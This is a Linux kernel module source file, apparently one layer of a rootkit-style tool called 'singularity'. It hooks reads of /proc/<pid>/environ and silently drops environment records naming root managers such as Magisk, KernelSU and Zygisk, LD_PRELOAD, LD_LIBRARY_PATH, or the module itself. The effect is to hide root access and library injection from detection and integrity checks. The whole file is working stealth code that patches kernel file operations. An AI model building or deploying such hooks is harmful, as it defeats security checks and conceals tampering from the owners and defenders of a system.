// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/<pid>/environ.  Environment variables can leak LD_PRELOAD,
 * LD_LIBRARY_PATH, and the names of root managers.  For adversary readers,
 * drop NUL-separated records containing suspicious tokens.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include "singularity_core.h"

static ssize_t (*orig_environ_read)(struct file *file, char __user *buf,
		size_t count, loff_t *ppos);

static bool sg_env_token_suspicious(const char *rec, size_t len)
{
	static const char *const tokens[] = {
		"singularity", "magisk", "kernelsu", "apatch", "zygisk",
		"lsposed", "riru", "LD_PRELOAD", "LD_LIBRARY_PATH",
	};
	int i;

	for (i = 0; i < ARRAY_SIZE(tokens); i++) {
		if (strnstr(rec, tokens[i], len))
			return true;
	}
	return false;
}

static ssize_t sg_environ_read(struct file *file, char __user *buf,
		size_t count, loff_t *ppos)
{
	ssize_t rc;
	pid_t tgid;
	char *kbuf, *out;
	size_t r = 0, w = 0, len;

	if (!orig_environ_read)
		return -EINVAL;

	rc = orig_environ_read(file, buf, count, ppos);
	if (rc <= 0)
		return rc;

	tgid = sg_pid_from_proc_file(file);
	if (!sg_gate_entry(tgid, current->tgid, HK_FLAG_ENVIRON))
		return rc;

	kbuf = kmalloc(rc + 1, GFP_KERNEL);
	if (!kbuf)
		return rc;
	if (copy_from_user(kbuf, buf, rc)) {
		kfree(kbuf);
		return rc;
	}
	kbuf[rc] = '\0';

	out = kmalloc(rc + 1, GFP_KERNEL);
	if (!out) {
		kfree(kbuf);
		return rc;
	}

	/* environ is a sequence of NUL-terminated KEY=VAL records. */
	len = rc;
	while (r < len) {
		size_t start = r;
		size_t rec_len;
		bool had_nul;

		while (r < len && kbuf[r] != '\0')
			r++;
		rec_len = r - start;
		had_nul = (r < len);
		if (had_nul)
			r++;

		if (sg_env_token_suspicious(kbuf + start, rec_len)) {
			sg_forensic_log(current->pid, "proc_environ",
					"hidden_env_var", 0);
			continue;
		}
		/*
		 * A final record truncated by the read has no terminator;
		 * copying rec_len+1 bytes then could write rc+1 bytes back
		 * into an rc-byte user buffer.
		 */
		memcpy(out + w, kbuf + start, rec_len);
		w += rec_len;
		if (had_nul)
			out[w++] = '\0';
	}

	if (w != len && copy_to_user(buf, out, w) == 0)
		rc = w;

	kfree(out);
	kfree(kbuf);
	return rc;
}

int l6_environ_install(void)
{
	if (!g_syms.environ_fops || !g_syms.environ_fops->read)
		return -ENOENT;

	return sg_install_hook("l6_environ", SG_HOOK_FNPTR,
		&g_syms.environ_fops->read, sg_environ_read,
		(void **)&orig_environ_read);
}

void l6_environ_uninstall(void)
{
	sg_uninstall_hook("l6_environ");
}
